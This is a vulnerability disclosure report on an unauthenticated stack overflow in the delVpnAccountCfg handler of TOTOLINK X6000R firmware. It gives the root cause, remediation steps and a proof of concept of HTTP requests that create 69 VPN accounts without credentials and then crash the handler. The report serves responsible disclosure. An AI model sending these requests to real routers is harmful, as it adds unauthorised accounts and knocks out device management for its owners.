# Report 05 — Unauthenticated Stack Buffer Overflow in delVpnAccountCfg (X6000R)

| Field | Details |
|---|---|
| Vendor | TOTOLINK |
| Product | X6000R |
| Firmware | V9.4.0cu.1360_B20241207 |
| SHA-256 | `32f11a6f07b1d8e8598ae1a028d9dca58096a7d3b8e0677f5285db3672e051b6` |
| Binary | `/usr/sbin/shttpd` (endpoint `POST /cgi-bin/cstecgi.cgi`) |
| Function | `delVpnAccountCfg` (callback `0x00428db0`, helper `0x00428758`) |
| CWE | CWE-121 / CWE-787 / CWE-306 |
| Auth required | No |
| CVSS 3.1 | 5.3 — AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:L (MEDIUM) |
| Firmware download | https://www.totolink.net/ (X6000R download page) |

## Summary

`delVpnAccountCfg` is reachable without authentication. Its helper collects the indices of accounts selected for deletion (`delRule0`, `delRule1`, …) into a **16-entry** stack array without checking the count. Because VPN accounts can also be added without authentication (`setVpnAccountCfg`), an attacker can create enough accounts and then send a delete request selecting all of them, writing past the array and over the stack canary; the request handler crashes.

## Root Cause

### Vulnerability — unbounded index array on the stack

```
POST /cgi-bin/cstecgi.cgi  {"topicurl":"delVpnAccountCfg","delRule0":"0", ..., "delRule68":"68"}   (no auth)
  -> record 0x0044acb8, auth flag = 0 -> callback 0x00428db0
  -> helper 0x00428758 (frame 0x180, canary at sp+0x178)
     -> int arr[16] @ sp+0x68
     -> for each present delRuleN: arr[count++] = atoi(value)   (0x00428c54-0x00428c60)  -- no bound
     -> 17th entry writes out of bounds; 69th entry overwrites the canary
  -> canary check fails -> crash
```

- The loop is bounded only by the number of stored accounts, which an unauthenticated attacker controls via `setVpnAccountCfg`.

## PoC

### Environment

- Vendor `/usr/sbin/shttpd` (AArch64) executed under QEMU user-mode/PRoot in rootless user, network and PID namespaces.
- Requests are real HTTP requests to the emulated web server, sent **without any cookie, token or prior login**.
- Loopback / synthetic LAN addresses only; no physical router or external network was contacted. Synthetic data only.

### Step 1 — Create 69 accounts (unauthenticated)

Repeat 69 times with distinct short synthetic usernames:

```http
POST /cgi-bin/cstecgi.cgi HTTP/1.1
Host: <router-ip>
Content-Type: application/json

{"topicurl":"setVpnAccountCfg","type":"2","addEffect":"1","user":"tN","pass":"Synthetic-N","desc":"N","limit":"1","ip":"0.0.0.0","netmask":"0.0.0.0","accessLimit":"0"}
```

### Step 2 — Control: delete request with 68 selections

The listener stays responsive; no crash.

### Step 3 — Trigger: delete request with 69 selections

```http
POST /cgi-bin/cstecgi.cgi HTTP/1.1
Host: <router-ip>
Content-Type: application/json

{"topicurl":"delVpnAccountCfg","delRule0":"0","delRule1":"1", ... ,"delRule68":"68"}
```

The connection closes without an HTTP response; QEMU reports `uncaught target signal 11 (Segmentation fault)`. A subsequent `{"topicurl":"getLoginCfg"}` request still returns HTTP 200.

### Oracle scripts

| File | Purpose |
|---|---|
| `runs/del_vpn_bounds_oracle_1.py`, `runs/run_del_vpn_bounds_oracle_1.sh` | Populate synthetic accounts and run the control |
| `runs/del_vpn_bounds_trigger_1.py`, `runs/run_del_vpn_bounds_trigger_1.sh` | Send the 69-selection delete request |

## Impact

- Unauthenticated out-of-bounds stack write in the web server; the delete request handler crashes.

**Preconditions:** network access to the web management interface; no credentials; at least 69 VPN accounts (can be created without credentials).

## Validation

| Item | Status |
|---|---|
| Environment | QEMU user-mode / PRoot, isolated namespaces (exact vendor web server) |
| Reproduction level | HTTP requests to the vendor web server (end-to-end within the emulator) |
| Authentication used | None (no cookie / token) |
| Network isolation | Loopback-only / private namespace |
| Controls | 68-selection request does not crash; listener answers afterwards |
| Data | Synthetic only |
| Physical device tested | No |
| Evidence artifacts | `runs/del_vpn_bounds_oracle_1.py`, `runs/del_vpn_bounds_trigger_1.py` |

## Limitations

- The stack canary is overwritten before the caller's saved return address is reached and the canary check runs before return, so control-flow hijacking was not demonstrated; the impact is a per-request crash, not a persistent outage.
- Behaviour on a physical device was not verified.

## Remediation

1. Require authentication for `delVpnAccountCfg` and the other VPN account topics.
2. Bound the selection loop by the array size (or allocate the array from the account count).
3. Validate each `delRuleN` index against the number of stored accounts.

## Credit

- Please credit: doanmanhducz (Dokja Doan)
